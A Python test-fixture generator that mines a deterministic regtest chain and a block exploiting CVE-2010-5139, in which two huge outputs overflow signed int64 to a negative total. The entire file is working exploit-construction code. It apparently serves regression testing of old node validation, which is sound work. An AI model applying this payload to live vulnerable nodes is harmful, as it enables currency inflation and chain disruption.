"""Deterministic CVE-2010-5139 (int64 output value overflow) fixture generator.

Generates:
  - 101 version-4 regtest blocks anchored on regtest genesis (using >20-minute
    timestamp spacing so testnet3-mode v0.7.2/v0.8.0 nodes accept min-difficulty PoW),
    paying Block #1's coinbase to P2SH(OP_TRUE).
  - Block #102 spending Block #1's mature 50 BTC coinbase into two outputs of
    9,223,372,036,854,277,039 satoshis each (unsigned sum 18,446,744,073,708,554,078
    sats wrapping as signed int64 to -997,538 sats).
"""

from __future__ import annotations

from functools import lru_cache
import hashlib
import struct

REGTEST_GENESIS_HASH = (
    "0f9188f13cb7b2c71f2a335e3a4fc328bf5beb436012afca590b1a11466e2206"
)
START_TIME = 1296688602
REGTEST_BITS = 0x207FFFFF
REDEEM_SCRIPT = b"\x51"  # OP_TRUE
OVERFLOW_OUTPUT_SATS = 9_223_372_036_854_277_039


def _dsha256(b: bytes) -> bytes:
    return hashlib.sha256(hashlib.sha256(b).digest()).digest()


def _hash160(b: bytes) -> bytes:
    h = hashlib.new("ripemd160")
    h.update(hashlib.sha256(b).digest())
    return h.digest()


def _encode_varint(n: int) -> bytes:
    if n < 0xFD:
        return struct.pack("<B", n)
    if n <= 0xFFFF:
        return b"\xfd" + struct.pack("<H", n)
    if n <= 0xFFFFFFFF:
        return b"\xfe" + struct.pack("<I", n)
    return b"\xff" + struct.pack("<Q", n)


def _encode_bip34_height(height: int) -> bytes:
    if height == 0:
        return b"\x00"
    if 1 <= height <= 16:
        return bytes([0x50 + height])
    out: list[int] = []
    n = height
    while n > 0:
        out.append(n & 0xFF)
        n >>= 8
    if out[-1] & 0x80:
        out.append(0x00)
    return bytes([len(out)]) + bytes(out)


def _bits_to_target(bits: int) -> int:
    exp = bits >> 24
    mant = bits & 0x007FFFFF
    if exp <= 3:
        return mant >> (8 * (3 - exp))
    return mant << (8 * (exp - 3))


def _merkle_root(tx_hashes: list[bytes]) -> bytes:
    level = list(tx_hashes)
    while len(level) > 1:
        if len(level) % 2 == 1:
            level.append(level[-1])
        level = [_dsha256(level[i] + level[i + 1]) for i in range(0, len(level), 2)]
    return level[0]


def _make_coinbase_tx(
    height: int, tag: bytes, spk: bytes, value_sats: int = 50_0000_0000
) -> tuple[bytes, bytes]:
    cb_scriptsig = _encode_bip34_height(height) + tag
    tx = (
        struct.pack("<I", 1)
        + b"\x01"
        + b"\x00" * 32
        + struct.pack("<I", 0xFFFFFFFF)
        + _encode_varint(len(cb_scriptsig))
        + cb_scriptsig
        + struct.pack("<I", 0xFFFFFFFF)
        + b"\x01"
        + struct.pack("<Q", value_sats)
        + _encode_varint(len(spk))
        + spk
        + struct.pack("<I", 0)
    )
    return tx, _dsha256(tx)


def _mine_block(
    prev_hash_le: bytes, blk_time: int, txs: list[tuple[bytes, bytes]]
) -> tuple[bytes, bytes]:
    mroot = _merkle_root([h for _, h in txs])
    target = _bits_to_target(REGTEST_BITS)
    nonce = 0
    while True:
        header = (
            struct.pack("<I", 4)
            + prev_hash_le
            + mroot
            + struct.pack("<III", blk_time, REGTEST_BITS, nonce)
        )
        h = _dsha256(header)
        if int.from_bytes(h, "little") <= target:
            raw = header + _encode_varint(len(txs)) + b"".join(t for t, _ in txs)
            return raw, h
        nonce += 1


@lru_cache(maxsize=4)
def _generate_bundle(seed: int = 5139) -> tuple[tuple[bytes, ...], bytes]:
    p2sh_spk = b"\xa9\x14" + _hash160(REDEEM_SCRIPT) + b"\x87"
    tag = b"CVE5139" + struct.pack("<I", seed)

    blocks: list[bytes] = []
    prev_hash = bytes.fromhex(REGTEST_GENESIS_HASH)[::-1]
    t = START_TIME
    cb1_txid_le = b""

    for h in range(1, 102):
        t += 1201
        cb_raw, cb_hash = _make_coinbase_tx(h, tag, p2sh_spk)
        if h == 1:
            cb1_txid_le = cb_hash
        blk_raw, prev_hash = _mine_block(prev_hash, t, [(cb_raw, cb_hash)])
        blocks.append(blk_raw)

    cb102_raw, cb102_hash = _make_coinbase_tx(102, tag, p2sh_spk)
    spend_scriptsig = bytes([len(REDEEM_SCRIPT)]) + REDEEM_SCRIPT
    overflow_tx = (
        struct.pack("<I", 1)
        + b"\x01"
        + cb1_txid_le
        + struct.pack("<I", 0)
        + _encode_varint(len(spend_scriptsig))
        + spend_scriptsig
        + struct.pack("<I", 0xFFFFFFFF)
        + b"\x02"
        + struct.pack("<Q", OVERFLOW_OUTPUT_SATS)
        + _encode_varint(len(p2sh_spk))
        + p2sh_spk
        + struct.pack("<Q", OVERFLOW_OUTPUT_SATS)
        + _encode_varint(len(p2sh_spk))
        + p2sh_spk
        + struct.pack("<I", 0)
    )
    overflow_hash = _dsha256(overflow_tx)
    blk102_raw, _ = _mine_block(
        prev_hash, t + 1201, [(cb102_raw, cb102_hash), (overflow_tx, overflow_hash)]
    )
    return tuple(blocks), blk102_raw


def build_seed_chain(seed: int = 5139) -> list[bytes]:
    """Return deterministic 101-block regtest seed chain for CVE-2010-5139."""
    blocks, _blk102 = _generate_bundle(seed)
    return list(blocks)


def build_int64_overflow_block(seed: int = 5139) -> bytes:
    """Return deterministic Block #102 triggering CVE-2010-5139 int64 output overflow."""
    _blocks, blk102 = _generate_bundle(seed)
    return blk102
